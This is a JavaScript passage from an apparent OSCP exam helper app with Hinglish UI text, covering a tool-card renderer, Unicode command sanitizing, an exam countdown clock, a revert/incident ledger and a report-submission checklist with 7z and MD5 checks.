function toolTierLabel(t){return({core:'CORE',conditional:'CONDITIONAL (shart par)',sensitive:'RULE-SENSITIVE',last:'LAST RESORT (aakhri sahara)'})[t]||t.toUpperCase()}
function toolTierClass(t){return t==='core'?'v16Core':t==='conditional'?'v16Conditional':t==='sensitive'?'v16Sensitive':'v16Last'}
function renderToolArsenal(){
 const grid=$('#toolGrid'),count=$('#toolCount');if(!grid||!count)return;
 const q=String($('#toolSearch')?.value||'').trim().toLowerCase(),scope=$('#toolScope')?.value||'best',cat=$('#toolCategory')?.value||'all',tier=$('#toolTier')?.value||'all';
 const rows=TOOL_ARSENAL.filter(x=>(scope==='all'||BEST_TOOL_IDS.has(x.id))&&(cat==='all'||x.category===cat)&&(tier==='all'||x.tier===tier)&&(!q||[x.name,x.category,x.tier,x.trigger,x.command,x.fallback,x.rule].join(' ').toLowerCase().includes(q)));
 count.textContent=`${rows.length} dikh rahe hain · ${scope==='best'?BEST_TOOL_IDS.size+' recommended hain':TOOL_ARSENAL.length+' kul hain'}`;
 grid.innerHTML=rows.map(x=>`<article class="toolCard"><div class="row" style="justify-content:space-between"><h3>${esc(x.name)}</h3><button class="btn toolCopy" data-tool="${esc(x.id)}">Copy karo</button></div><div class="toolMeta"><span class="chip">${esc(x.category)}</span><span class="v16Tier ${toolTierClass(x.tier)}">${toolTierLabel(x.tier)}</span></div><div class="toolWhen"><b>Kab use karo:</b> ${esc(x.trigger)}</div><pre class="toolCmd">${esc(x.command)}</pre><div class="toolWhen"><b>Fallback / validation:</b> ${esc(x.fallback)}</div>${x.rule?`<div class="toolRule ${x.tier==='sensitive'?'sensitive':''}"><b>Rule:</b> ${esc(x.rule)}</div>`:''}${x.reviewed?`<div class="tiny">Review kiya gaya ${esc(x.reviewed)} — exam se pehle phir check karo.</div>`:''}${x.ref?`<div class="toolWhen"><button class="btn" type="button" data-openref="${esc(x.ref)}">Reference →</button></div>`:''}</article>`).join('')||'<div class="toolEmpty">In filters se koi tool match nahi karta.</div>';
 $$('.toolCopy').forEach(b=>b.onclick=async()=>{const x=TOOL_ARSENAL.find(y=>y.id===b.dataset.tool);if(!x)return;await guardedCopyText(sanitizeUnicode(x.command),x.name+' command',null,{allowPlaceholders:false,statusEl:b})});
 $$('[data-openref]').forEach(b=>b.onclick=()=>{if(typeof openRef==='function')openRef(b.dataset.openref)});
}
function initToolArsenal(){
 const c=$('#toolCategory');if(!c)return;
 const old=c.value||'all';c.innerHTML='<option value="all">Saari categories</option>'+[...new Set(TOOL_ARSENAL.map(x=>x.category))].sort().map(x=>`<option value="${esc(x)}">${esc(x)}</option>`).join('');c.value=old;
 ['toolSearch','toolScope','toolCategory','toolTier'].forEach(id=>{const e=$('#'+id);if(e)e.addEventListener(id==='toolSearch'?'input':'change',renderToolArsenal)});
 $('#toolReset').onclick=()=>{$('#toolSearch').value='';$('#toolScope').value='best';$('#toolCategory').value='all';$('#toolTier').value='all';renderToolArsenal()};
 renderToolArsenal();
}

/* Unicode / smart-quote hygiene */
function unicodeProblems(s){
 const hits=[],rules=[[/[\u2018\u2019\u201A\u201B]/g,'smart single quote'],[/[\u201C\u201D\u201E\u201F]/g,'smart double quote'],[/[\u2013\u2014\u2212]/g,'Unicode dash/minus'],[/\u00A0/g,'non-breaking space'],[/[\u200B-\u200D\uFEFF]/g,'zero-width character']];
 for(const [re,name] of rules){re.lastIndex=0;if(re.test(s))hits.push(name)}return hits;
}
function sanitizeUnicode(s){return String(s||'').replace(/[\u2018\u2019\u201A\u201B]/g,"'").replace(/[\u201C\u201D\u201E\u201F]/g,'"').replace(/[\u2013\u2014\u2212]/g,'-').replace(/\u00A0/g,' ').replace(/[\u200B-\u200D\uFEFF]/g,'')}
const v14LintBase=lintCommand;
lintCommand=function(cmd){const r=v14LintBase(cmd),p=unicodeProblems(cmd);if(p.length)r.issues.unshift({sev:'block',title:'Unicode / smart-quote formatting mila',why:`Mila: ${p.join(', ')}. Target ya tool ko dosh dene se pehle sanitize/re-type karo.`,code:'unicode-format'});return r};
function showUnicode(){const before=$('#guardCommand').value,after=sanitizeUnicode(before),p=unicodeProblems(before);$('#unicodeSanitizeResult').innerHTML=p.length?`Mila <b>${esc(p.join(', '))}</b>.${before!==after?'<div class="unicodeDiff" style="margin-top:7px">'+esc(after)+'</div>':''}`:'Koi risky Unicode formatting nahi mili.';return after}
$('#sanitizeGuardCommand').onclick=()=>{const s=showUnicode();$('#guardCommand').value=s;$('#guardResults').innerHTML=guardIssuesHTML(lintCommand(s));toast('Formatting sanitize ho gayi')};
$('#copySanitizedCommand').onclick=async()=>await guardedCopyText(sanitizeUnicode($('#guardCommand').value),'Sanitized command',$('#guardResults'),{statusEl:$('#copySanitizedCommand')});

/* Exam clock */
function fmtRemain(ms){if(ms<=0)return'00:00:00';let s=Math.floor(ms/1000),h=Math.floor(s/3600);s%=3600;const m=Math.floor(s/60);s%=60;return`${String(h).padStart(2,'0')}:${String(m).padStart(2,'0')}:${String(s).padStart(2,'0')}`}
function addLocalHours(d,h,m){return new Date(d.getFullYear(),d.getMonth(),d.getDate(),d.getHours()+h,d.getMinutes()+m)}
function clockDates(){if(!examClock.start)return null;const start=new Date(examClock.start);if(Number.isNaN(+start))return null;const attackEnd=addLocalHours(start,23,45),reportEnd=addLocalHours(attackEnd,24,0);const dstWarn=Math.abs((+attackEnd-+start)-(23*60+45)*60000)>=30*60000||Math.abs((+reportEnd-+attackEnd)-24*60*60000)>=30*60000;return{start,attackEnd,reportEnd,dstWarn}}
/* #801: data-pre-exam-only was dead metadata — nothing consumed it. One
   delegated guard: while the attack window is live, a pre-exam-only link
   needs an explicit confirm; every click is logged to the attempt ledger. */
document.addEventListener('click',e=>{
 const a=e.target?.closest?.('a[data-pre-exam-only]');if(!a)return;
 let live=false;try{const d=clockDates(),now=new Date();live=!!d&&now>=d.start&&now<d.attackEnd}catch(_){}
 try{const l=safeStoredArray('oscp_v16_attemptLedger');l.push({at:new Date().toISOString(),action:'pre-exam link',target:a.href,live});safeStoreSet('oscp_v16_attemptLedger',JSON.stringify(l.slice(-50)))}catch(_){}
 if(live&&!confirm('Sirf pre-exam ke liye — attack window live hai. Ise kholne se app chhutega aur exam rules toot sakte hain. Jaari rakhun?'))e.preventDefault();
},true);
function renderClock(){
 if(!$('#examStart'))return;const d=clockDates(),now=new Date();
 // Countdown refresh must NEVER overwrite datetime-local while the operator is editing it.
 if(!d){$('#attackCountdown').textContent='--:--:--';$('#reportCountdown').textContent='--:--:--';$('#clockPhase').textContent='Exam start time set karo.';$('#clockDeadlines').innerHTML='';const u0=$('#clockUtcLine');if(u0)u0.textContent='Koi exam start set nahi hai.';renderOperatorClock();return}
 $('#attackCountdown').textContent=now>=d.attackEnd?'EXPIRED (samay khatm)':fmtRemain(+d.attackEnd-now);$('#reportCountdown').textContent=now>=d.reportEnd?'EXPIRED (samay khatm)':fmtRemain(+d.reportEnd-now);
 let phase='BEFORE EXAM (exam se pehle)';if(now>=d.start&&now<d.attackEnd)phase='ATTACK WINDOW (attack ka samay)';else if(now>=d.attackEnd&&now<d.reportEnd)phase='REPORTING WINDOW (report ka samay)';else if(now>=d.reportEnd)phase='REPORT DEADLINE PASSED (deadline nikal gayi)';
 const cp=$('#clockPhase'),tz=Intl.DateTimeFormat().resolvedOptions().timeZone||'local time';cp.textContent='';const cpb=document.createElement('b');cpb.textContent=phase;cp.append(cpb,document.createTextNode(' · attack khatm hoga '+d.attackEnd.toLocaleString()+' · report deadline hai '+d.reportEnd.toLocaleString()+' ('+tz+')'+(now<d.start?' · shuru hoga '+fmtRemain(+d.start-now):'')+(d.dstWarn?' · is window me DST transition hai — wall-clock deadlines hain, proctor time check karo':'')));
 /* #939: the UTC line is live — local start with its UTC equivalent. */
 const utc=$('#clockUtcLine');if(utc)utc.textContent='Start: '+d.start.toLocaleString()+' (= '+d.start.toISOString().replace('T',' ').slice(0,19)+' UTC)';
 /* #509/#959/#960: deadlines are text, not disabled checkboxes — the
   confirm-email checkbox is the only real control here. */
 const dl=$('#clockDeadlines');
 if(dl){
  if(dl.querySelector('#clockConfirmEmail')){
   const a=$('#clockDlAttack'),r=$('#clockDlReport');
   if(a)a.textContent=now>=d.attackEnd?'✓':'✗';if(r)r.textContent=now>=d.reportEnd?'✓':'✗';
  }else{
   dl.innerHTML=`<div><span id="clockDlAttack">${now>=d.attackEnd?'✓':'✗'}</span> Attack window khatm — proof values control panel me pehle se hone chahiye</div><div><span id="clockDlReport">${now>=d.reportEnd?'✓':'✗'}</span> Report deadline aa gayi</div><label><input id="clockConfirmEmail" type="checkbox" ${submissionState.confirmEmail?'checked':''}> Submission acknowledgement mil gaya</label><p class="tiny">Official proctor/control-panel timing is local clock se upar hai</p>`;
   $('#clockConfirmEmail').onchange=e=>{submissionState.confirmEmail=e.target.checked;saveSubmission()};
  }
 }
 renderOperatorClock();
}
/* #543: the operator clock mirrors the clock view's phases and stops
   urging submit/upload once the window has passed. */
function renderOperatorClock(){const r=$('#operatorClock'),d=clockDates();if(!r)return;if(!r.querySelector('.opClockLabel')){r.innerHTML='<b class="opClockLabel"></b> <span class="opClockRemain"></span><br><span class="tiny opClockNote"></span><br><button class="btn opClockOpen">Clock →</button>';r.querySelector('.opClockOpen').onclick=()=>switchView('clockView')}if(!d){r.querySelector('.opClockLabel').textContent='Configured nahi hai.';r.querySelector('.opClockRemain').textContent='';r.querySelector('.opClockNote').textContent='Exam start time set karo.';r.querySelector('.opClockOpen').textContent='Clock set karo →';return}const now=new Date();let label,remain,note;
 if(now<d.start){label='BEFORE EXAM (exam se pehle)';remain=+d.start-now;note='Exam shuru nahi hua — proctor/control-panel time check karo.';}
 else if(now<d.attackEnd){label='ATTACK';remain=+d.attackEnd-now;note='Attack khatm hone se pehle proof values submit karo.';}
 else if(now<d.reportEnd){label='REPORTING';remain=+d.reportEnd-now;note='Deadline se pehle final archive upload karo.';}
 else{label='REPORT DEADLINE PASSED (deadline nikal gayi)';remain=0;note='Reporting window band ho gayi hai.';}
 r.querySelector('.opClockLabel').textContent=label+':';r.querySelector('.opClockRemain').textContent=label==='REPORT DEADLINE PASSED (deadline nikal gayi)'?'EXPIRED (samay khatm)':fmtRemain(remain);r.querySelector('.opClockNote').textContent=note;r.querySelector('.opClockOpen').textContent='Clock →'}
const clockStartInput=$('#examStart'),clockFeedback=$('#clockInputFeedback');
function clockLocalValue(d){const z=n=>String(n).padStart(2,'0');return `${d.getFullYear()}-${z(d.getMonth()+1)}-${z(d.getDate())}T${z(d.getHours())}:${z(d.getMinutes())}`;}
function clockFeedbackText(t){if(clockFeedback)clockFeedback.textContent=t;}
function syncClockInputFromSaved(){clockStartInput.value=examClock.start||'';clockStartInput.defaultValue=clockStartInput.value;}
syncClockInputFromSaved();
clockStartInput.oninput=()=>clockFeedbackText('Start time save nahi hua — Save click karo.');
$('#saveExamClock').onclick=()=>{
 const v=clockStartInput.value,d=new Date(v);
 if(!v||!clockStartInput.validity.valid||!Number.isFinite(+d)){clockFeedbackText('Valid local date aur time chuno.');return;}
 examClock.start=v;clockStartInput.defaultValue=v;safeStoreSet(STORE+'examClock',JSON.stringify(examClock));v9Dirty=true;
 /* #924: a new exam clock start resets solo mode — a practice filter must
    not silently hide most of the reference on exam day. */
 try{window.OSCP_V25?.setSolo?.(false)}catch(_){}
 renderClock();clockFeedbackText('Save ho gaya: '+d.toLocaleString());toast('Exam clock save ho gaya');
};
$('#clockNowStart').onclick=()=>{clockStartInput.value=clockLocalValue(new Date());$('#saveExamClock').click();};
$('#clearExamClock').onclick=()=>{examClock={start:''};safeStoreRemove(STORE+'examClock');v9Dirty=true;syncClockInputFromSaved();renderClock();clockFeedbackText('Exam start time clear ho gaya.');};
setInterval(renderClock,1000);

/* Revert ledger */
function upgradeV14Target(t){t=upgradeV13Target(t);t.revertEpoch=+t.revertEpoch||0;t.needsReestablish=!!t.needsReestablish;t.reestablishNote=t.reestablishNote||'';return t}
targets=targets.map(upgradeV14Target);
const v14NewTargetBase=newTarget;newTarget=function(){return upgradeV14Target(v14NewTargetBase())};
function saveReverts(){safeStoreSet(STORE+'revertState',JSON.stringify(revertState));v9Dirty=true;renderReverts();renderOperatorReverts()}
function renderRevertSelectors(){const o=targets.map(t=>`<option value="${esc(t.id)}">${esc(targetLabel(t))}</option>`).join('');['revertTarget','incidentTarget'].forEach(id=>{const s=$('#'+id);if(s){s.innerHTML=o||'<option value="">Koi target nahi</option>';s.value=activeTargetId||targets[0]?.id||''}})}
function renderReverts(){
 if(!$('#revertUsed'))return;renderRevertSelectors();const used=+revertState.bankUsed||0;$('#revertUsed').textContent=used;$('#revertRemaining').textContent=Math.max(0,24-used);$('#revertResetState').textContent=revertState.resetUsed?'used':'available';$('#incidentCount').textContent=(revertState.ledger||[]).filter(x=>x.kind==='incident').length;
 const pending=targets.filter(t=>t.needsReestablish);$('#reestablishQueue').innerHTML=pending.length?pending.map(t=>`<div class="ledgerItem revert"><div class="row" style="justify-content:space-between"><div><b>${esc(targetLabel(t))}</b> · epoch ${t.revertEpoch}<div class="tiny">${esc(t.reestablishNote||'Purana access/path phir establish karo.')}</div></div><button class="btn reestDone" data-tid="${esc(t.id)}">Phir establish ho gaya</button></div></div>`).join(''):'Koi nahi.';
 $$('.reestDone').forEach(b=>b.onclick=()=>{const t=targets.find(x=>x.id===b.dataset.tid);t.needsReestablish=false;logEvent(t,'revert','Revert ke baad purana access/path phir establish ho gaya');saveTargets();renderReverts()});
 $('#incidentLedger').innerHTML=(revertState.ledger||[]).length?(revertState.ledger||[]).slice().reverse().map(x=>`<div class="ledgerItem ${x.kind}"><div class="row" style="justify-content:space-between"><b>${esc(x.kind.toUpperCase())} · ${esc(x.target||'global')}</b><span class="tiny">${new Date(x.at).toLocaleString()}</span></div><div>${esc(x.text)}</div>${x.detail?`<div class="tiny">${esc(x.detail)}</div>`:''}</div>`).join(''):'<div class="muted">Koi revert/incident log nahi hua.</div>';renderOperatorReverts();
}
$('#logRevert').onclick=()=>{const t=targets.find(x=>x.id===$('#revertTarget').value);if(!t)return;if((+revertState.bankUsed||0)>=24){alert('Current local 24-revert bank khatm ho gaya hai. One-time reset tabhi log karo jab tumne use OffSec control panel me sach me reset kiya ho.');return}if(!confirm(`Revert log karun, target: ${targetLabel(t)}?\n\nRevert target ko original state par le jata hai aur target-side changes kho jate hain.`))return;if($('#revertCheckpoint').checked)snapshotNow(`pre-revert ${targetLabel(t)}`);const reason=$('#revertReason').value,note=$('#revertRestoreNote').value.trim();revertState.bankUsed=(+revertState.bankUsed||0)+1;t.revertEpoch++;t.needsReestablish=true;t.reestablishNote=note||'Purana foothold/tunnel/target-side changes phir establish karo.';revertState.ledger.push({kind:'revert',at:Date.now(),target:targetLabel(t),targetId:t.id,text:`Revert log ho gaya: ${reason}`,detail:t.reestablishNote});logEvent(t,'revert',`Revert epoch ${t.revertEpoch}: ${reason}`);saveTargets();saveReverts();$('#revertRestoreNote').value='';toast('Revert log ho gaya')};
$('#logRevertReset').onclick=()=>{if(revertState.resetUsed){alert('One-time reset pehle se used marked hai.');return}if(!confirm('Tabhi jaari rakho jab tumne OffSec revert limit sach me reset ki ho.'))return;revertState.ledger.push({kind:'support',at:Date.now(),target:'global',text:`Revert-limit reset log ho gaya, ${revertState.bankUsed||0} use(s) ke baad.`,detail:'Naya local 24-revert bank shuru ho gaya.'});revertState.resetUsed=true;revertState.bankUsed=0;saveReverts()};
$('#logIncident').onclick=()=>{const t=targets.find(x=>x.id===$('#incidentTarget').value),s=$('#incidentSymptom').value.trim(),a=$('#incidentActions').value.trim();if(!s)return;revertState.ledger.push({kind:'incident',at:Date.now(),target:targetLabel(t),targetId:t?.id||'',text:s,detail:`${a}${$('#incidentProctor').checked?' · proctor/support se sampark kiya':''}`});if(t)logEvent(t,'incident',s);saveTargets();saveReverts();$('#incidentSymptom').value='';$('#incidentActions').value='';$('#incidentProctor').checked=false};
function incidentMarkdown(){return`# OSCP Revert / Technical Incident Ledger\n\nGenerated: ${new Date().toISOString()}\n\nCurrent bank: ${revertState.bankUsed||0}/24 used\nOne-time reset used: ${revertState.resetUsed?'yes':'no'}\n\n`+(revertState.ledger||[]).map(x=>`## ${new Date(x.at).toISOString()} — ${x.kind.toUpperCase()} — ${x.target||'global'}\n\n${x.text}\n\n${x.detail||''}\n`).join('\n')}
$('#exportIncidentLedger').onclick=()=>downloadText('OSCP-revert-incident-ledger.md',incidentMarkdown(),'text/markdown');
function renderOperatorReverts(){const r=$('#operatorReverts');if(!r)return;r.innerHTML=`Current bank: <b>${revertState.bankUsed||0}/24</b> · reset ${revertState.resetUsed?'used':'available'}<br><span class="tiny">${targets.filter(t=>t.needsReestablish).length} target(s) ko phir establish karna hai · ${(revertState.ledger||[]).filter(x=>x.kind==='incident').length} incident(s)</span><br><button class="btn" id="opRevertOpen">Ledger →</button>`;$('#opRevertOpen').onclick=()=>switchView('revertView')}

/* Submission gate */
const SUB_CHECKS=[['reportOrderVerified','Target sections, IPs aur report order control panel se verify kiye'],['pdfReviewed','Export ke baad final PDF visually review kiya'],['createdOnKali','7z Kali se banaya aur upload kiya'],['archiveOnlyPdf','Archive me sirf final PDF hai'],['noPassword','7z archive password protected NAHI hai'],['archiveUnder200','Archive ≤ 200 MB hai'],['uploaded','Archive reporting window ke andar upload kiya'],['md5Match','Upload-site MD5 local MD5 ke barabar hai'],['submitClicked','Final Submit File button click kiya'],['confirmEmail','Acknowledgement/confirmation mil gaya']];
function saveSubmission(){safeStoreSet(STORE+'submissionState',JSON.stringify(submissionState));renderSubmission();renderClock()}
function expectedReportNames(){const o=($('#subOsid')?.value||submissionState.osid||'').trim().toUpperCase(),ok=/^OS-\d{5}$/.test(o);return o&&ok?{pdf:`OSCP-${o}-Exam-Report.pdf`,archive:`OSCP-${o}-Exam-Report.7z`,osidOk:true}:{pdf:'OSCP-OS-XXXXX-Exam-Report.pdf',archive:'OSCP-OS-XXXXX-Exam-Report.7z',osidOk:false,osidNote:o?'OSID OS-##### format me nahi hai — Exam Control Panel wala OSID use karo.':'OSID daala nahi gaya — jab tak na daalo, filename checks pass nahi ho sakte.'}}
const OFFSEC_ARCHIVE_MAX_BYTES=200000000;function archiveWithinLimit(bytes){return Number.isFinite(+bytes)&&+bytes<=OFFSEC_ARCHIVE_MAX_BYTES}
function renderSubmission(){if(!$('#submissionChecklist'))return;$('#subOsid').value=submissionState.osid||'';$('#subOsid').defaultValue=$('#subOsid').value;const ml=$('#subMd5Local'),ms=$('#subMd5Site');if(ml){ml.value=submissionState.md5Local||'';ml.defaultValue=ml.value}if(ms){ms.value=submissionState.md5Site||'';ms.defaultValue=ms.value}const r7a=$('#subRan7zA'),r7l=$('#subRan7zL'),rMd=$('#subRanMd5');if(r7a)r7a.checked=!!submissionState.ran7zA;if(r7l)r7l.checked=!!submissionState.ran7zL;if(rMd)rMd.checked=!!submissionState.ranMd5;const rb=$('#subRestore');if(rb){let has=false;try{has=!!safeStoredRecord(STORE+'lastSubmissionState',null)}catch(_){}rb.disabled=!has}const n=expectedReportNames();$('#expectedNames').textContent=`PDF: ${n.pdf}\n7z:  ${n.archive}`+(n.osidOk?'':`\n${n.osidNote||'OSID daala nahi gaya'}`);const sc=$('#submissionCommands');if(sc)sc.textContent=`7z a ${n.archive} ${n.pdf}\n7z l ${n.archive}\nmd5sum ${n.archive}\n# Kali se upload karo → upload-site MD5 compare karo → Submit File click karo → acknowledgement email confirm karo`;$('#submissionChecklist').innerHTML=SUB_CHECKS.map(([k,l])=>`<label><input class="subCheck" data-sk="${k}" type="checkbox" ${submissionState[k]?'checked':''}> ${esc(l)}</label>`).join('');$$('.subCheck').forEach(x=>x.onchange=()=>{submissionState[x.dataset.sk]=x.checked;saveSubmission()});const critical=SUB_CHECKS.map(x=>x[0]).filter(k=>!submissionState[k]);const critLabels=critical.map(k=>SUB_CHECKS.find(x=>x[0]===k)?.[1]||k);
/* R1 #824 / R2 #863 (2 Dec 2026): the workspace and report gates already
   share ONE per-target evidence store — both render through renderGate
   from the same t.evidence, so they cannot drift from each other. The
   submission checklist is deliberately NOT derived from that store:
   reportOrderVerified is a per-submission HUMAN attestation ("target
   sections, IPs and report order verified against the control panel"),
   a different fact from per-target evidence completeness. Deriving it
   from t.evidence would let the submission gate pass without anyone
   checking report order/IPs against the control panel — it would weaken
   the gate, so it stays a checkbox the candidate must tick. What the
   shared store does buy is a drift warning: when the attestation is
   ticked while the active target's required evidence is still missing,
   the gate says so instead of staying silent. (The reverse direction —
   evidence complete but the attestation unticked — is already covered:
   the checklist shows it unchecked and the summary stays NOT
   SUBMISSION-COMPLETE.) An evidence change re-renders this summary via
   renderGate's onchange, so the warning stays live. */
const _subT=activeTarget(),_subMiss=_subT?evidenceMissing(_subT):[];
const _subDrift=submissionState.reportOrderVerified&&_subMiss.length?`<div class="auditIssue"><b>Report order attest kiya gaya, par evidence adhoora hai.</b><div class="tiny">Active target (${esc(targetLabel(_subT))}) me abhi bhi missing hai: ${esc(_subMiss.join(', '))}. Submit karne se pehle report gate phir check karo — attestation evidence ka badal nahi hai.</div></div>`:'';
$('#submissionSummary').innerHTML=(!critical.length?'<div class="auditIssue ok"><b>Mechanical submission gate poora hai.</b></div>':(critical.length===1&&critical[0]==='confirmEmail'?'<div class="auditIssue"><b>Mechanical checks poore hain — acknowledgement abhi pending hai.</b><div class="tiny">Jab tak acknowledgement/confirmation email na aaye, laptop band mat karo.</div></div>':`<div class="auditIssue p0"><b>SUBMISSION POORA NAHI HAI</b><div class="tiny">Critical missing hai: ${critLabels.join(', ')}</div></div>`))+_subDrift}
$('#subOsid').oninput=()=>{submissionState.osid=$('#subOsid').value.trim().toUpperCase();saveSubmission()};
$('#subPdf').onchange=async e=>{const f=e.target.files[0];if(!f)return;const n=expectedReportNames(),sig=new TextDecoder().decode(new Uint8Array(await f.slice(0,5).arrayBuffer())),head=new TextDecoder().decode(new Uint8Array(await f.slice(0,2000000).arrayBuffer())),pages=(head.match(/\/Type\s*\/Page[^s]/g)||[]).length,ok=n.osidOk&&f.name===n.pdf&&sig.startsWith('%PDF-')&&f.size>0&&pages>0;$('#subPdfResult').innerHTML=`<div class="fileCheck ${ok?'ok':'bad'}"><b>${esc(f.name)}</b><br>${n.osidOk?'✅':'❌'} OSID format (OS-#####)<br>${f.name===n.pdf?'✅':'❌'} exact filename<br>${sig.startsWith('%PDF-')?'✅':'❌'} PDF signature<br>${f.size>0?'✅':'❌'} non-empty hai<br>${pages>0?'✅ '+pages+' page(s)':'❌ 0 pages hain'}<br>${bytes(f.size)}</div>`};
$('#subArchive').onchange=async e=>{const f=e.target.files[0];if(!f){submissionState.archiveChecked=null;safeStoreSet(STORE+'submissionState',JSON.stringify(submissionState));$('#subArchiveResult').innerHTML='';return}const n=expectedReportNames(),h=new Uint8Array(await f.slice(0,6).arrayBuffer()),sig=[0x37,0x7a,0xbc,0xaf,0x27,0x1c].every((v,i)=>h[i]===v),size=archiveWithinLimit(f.size),name=n.osidOk&&f.name===n.archive;submissionState.archiveUnder200=size;submissionState.archiveChecked={name:f.name,size:f.size,lastModified:f.lastModified||0,at:Date.now()};safeStoreSet(STORE+'submissionState',JSON.stringify(submissionState));$('#subArchiveResult').innerHTML=`<div class="fileCheck ${sig&&size&&name?'ok':'bad'}"><b>${esc(f.name)}</b><br>${name?'✅':'❌'} exact filename<br>${sig?'✅':'❌'} 7z signature<br>${size?'✅':'❌'} ≤ 200 MB conservative limit (${bytes(f.size)})<br><span class="tiny">Format + name + size sahi lag rahe hain — contents verified NAHI hain. Locally <code>7z l</code> chalao aur confirm karo ki archive me sirf exact final PDF hai. Phir Submit File click karne se pehle local MD5 ko upload-site MD5 se compare karo.</span></div>`;renderSubmission()};
/* #860/#861/#862/#955: the submission gate verifies MD5 + 7z contents from
   pasted evidence instead of trusting manual ticks; Reset keeps one restore. */
function subMd5Check(){const norm=s=>String(s||'').trim().toLowerCase().replace(/\s+/g,'');const a=norm($('#subMd5Local')?.value),b=norm($('#subMd5Site')?.value);submissionState.md5Local=a;submissionState.md5Site=b;const ok=/^[0-9a-f]{32}$/.test(a)&&a===b;submissionState.md5Match=ok;if(ok)submissionState.ranMd5=true;const r=$('#subMd5Result');if(r)r.textContent=!a&&!b?'':ok?'✓ MD5s match karte hain':(a&&b)?'✗ MD5s alag hain — jab tak match na hon, submit mat karo':'Compare karne ke liye dono MD5s daalo';saveSubmission()}
function sub7zCheck(){const t=$('#sub7zList')?.value||'';const n=expectedReportNames();const files=t.split('\n').map(l=>{const m=l.match(/^\d{4}-\d{2}-\d{2}\s+\d{2}:\d{2}:\d{2}\s+\S+\s+\d+\s+\d+\s+(.+)$/);return m?m[1].trim():null}).filter(Boolean);const ok=files.length===1&&files[0]===n.pdf;submissionState.archiveOnlyPdf=ok;if(ok)submissionState.ran7zL=true;const r=$('#sub7zResult');if(r)r.textContent=!t.trim()?'':ok?'✓ Archive me sirf hai: '+n.pdf:files.length?('✗ Archive list karta hai '+files.length+' file(s): '+files.slice(0,3).join(', ')):'✗ Pasted output me koi file entry nahi mili — poora 7z l output paste karo';saveSubmission()}
$('#subMd5Local').oninput=subMd5Check;$('#subMd5Site').oninput=subMd5Check;$('#sub7zList').oninput=sub7zCheck;
[['subRan7zA','ran7zA'],['subRan7zL','ran7zL'],['subRanMd5','ranMd5']].forEach(([id,k])=>{const el=$('#'+id);if(el)el.onchange=()=>{submissionState[k]=el.checked;saveSubmission()}});
$('#subPdfClear').onclick=()=>{$('#subPdf').value='';$('#subPdfResult').innerHTML=''};
$('#subArchiveClear').onclick=()=>{$('#subArchive').value='';$('#subArchiveResult').innerHTML='';submissionState.archiveUnder200=false;submissionState.archiveOnlyPdf=false;saveSubmission()};
$('#subRestore').onclick=()=>{let last=null;try{last=safeStoredRecord(STORE+'lastSubmissionState',null)}catch(_){}if(!last){toast('Restore karne ke liye koi saved checklist nahi hai');return}submissionState=last;saveSubmission();toast('Aakhri checklist restore ho gayi')};
$('#subReset').onclick=()=>{if(confirm('Submission checklist reset karun? Current state ek restore ke liye rakha jayega.')){try{safeStoreSet(STORE+'lastSubmissionState',JSON.stringify(submissionState))}catch(_){}submissionState={osid:submissionState.osid||''};['subPdf','subArchive'].forEach(id=>{const el=$('#'+id);if(el)el.value=''});['subPdfResult','subArchiveResult','subMd5Result','sub7zResult'].forEach(id=>{const el=$('#'+id);if(el)el.innerHTML=''});const ml=$('#subMd5Local'),ms=$('#subMd5Site'),zl=$('#sub7zList');if(ml)ml.value='';if(ms)ms.value='';if(zl)zl.value='';saveSubmission()}};$('#copySubmissionCommands').onclick=async()=>{const ok=await copyText($('#submissionCommands').textContent||'');setCopyStatus($('#copySubmissionCommands'),ok,'Final submission commands copy ho gaye','Browser ne copy block kiya');toast(ok?'Final submission commands copy ho gaye':'Browser ne copy block kiya')};

/* Compatibility */
function normVersion(s){const m=String(s||'').match(/(?:version[:\s]*|v)(\d+(?:\.\d+){1,3}(?:[-~._a-z0-9]+)?)/i)||String(s||'').match(/\b(\d+(?:\.\d+){1,3}(?:[-~._a-z0-9]+)?)\b/i);return m?m[1]:''}
function findPreflightTool(ref){if(!preflightData?.tools)return null;for(const k of ref.keys){const x=preflightData.tools.find(t=>String(t.tool).toLowerCase()===k.toLowerCase());if(x)return x}return null}
function compatibilityRows(){return V16_TOOL_REF.map(ref=>{const x=findPreflightTool(ref);if(!x)return{...ref,installed:'',status:'unknown',msg:'Imported preflight me maujood nahi hai.'};if(!x.present)return{...ref,installed:'missing',status:'bad',msg:'Command nahi mila.'};const inst=normVersion(x.version||x.path),ok=inst&&String(inst).startsWith(String(ref.version));return{...ref,installed:inst||x.version||x.path,status:ok?'ok':'warn',msg:ok?'Embedded reference se match karta hai.':'Version alag hai ya exactly parse nahi ho saka — local help/syntax verify karo.'}})}
function renderCompat(){if(!$('#compatBody'))return;const rows=compatibilityRows();$('#compatBody').innerHTML=rows.map(r=>`<tr><td><b>${esc(r.name)}</b><div class="tiny">${esc(r.verified)}</div></td><td>${esc(r.version)}</td><td>${esc(r.installed||'koi preflight nahi')}</td><td class="${r.status==='ok'?'compatOk':r.status==='bad'?'compatBad':'compatWarn'}">${r.status.toUpperCase()}</td><td>${esc(r.msg)}<div class="tiny">${esc(r.note)}</div></td></tr>`).join('');$('#fallbackLadders').innerHTML=FALLBACK_LADDERS.map(([a,b,c])=>`<div class="fallbackCard"><b>${esc(a)}</b><div class="journalCmd">${esc(b)}</div><div class="tiny">${esc(c)}</div></div>`).join('');const mini=$('#freshCompatMini'),ok=rows.filter(r=>r.status==='ok').length,w=rows.filter(r=>r.status==='warn').length,b=rows.filter(r=>r.status==='bad').length;if(mini)mini.innerHTML=preflightData?`<b>${ok}</b> match · <b>${w}</b> drift · <b>${b}</b> missing`:'Installed versions compare karne ke liye optional inventory JSON import karo.'}
$('#compatOpenSession').onclick=()=>switchView('sessionView');$('#freshOpenCompat').onclick=()=>switchView('compatView');

/* Evidence confusion + revert consistency */
function evidenceConfusionIssues(t){const mine=evidenceVault.filter(e=>e.targetId===t.id),others=evidenceVault.filter(e=>e.targetId!==t.id),names=new Set(others.map(e=>e.name.toLowerCase())),hashes=new Set(others.map(e=>e.sha256)),out=[];for(const e of mine){if(names.has(e.name.toLowerCase()))out.push(`Filename "${e.name}" doosre target par bhi use ho raha hai.`);if(e.sha256&&hashes.has(e.sha256))out.push(`SHA-256, file "${e.name}" ke liye, doosre target ko bhi assigned hai.`);const token=String(t.ip||t.host||'').toLowerCase();if(['proof','local-proof'].includes(e.kind)&&token&&!e.name.toLowerCase().includes(token))out.push(`Proof-class file "${e.name}" target ko identify nahi karti: ${token} — uske local filename me.`)}return[...new Set(out)]}
const v14AuditBase=consistencyAudit;
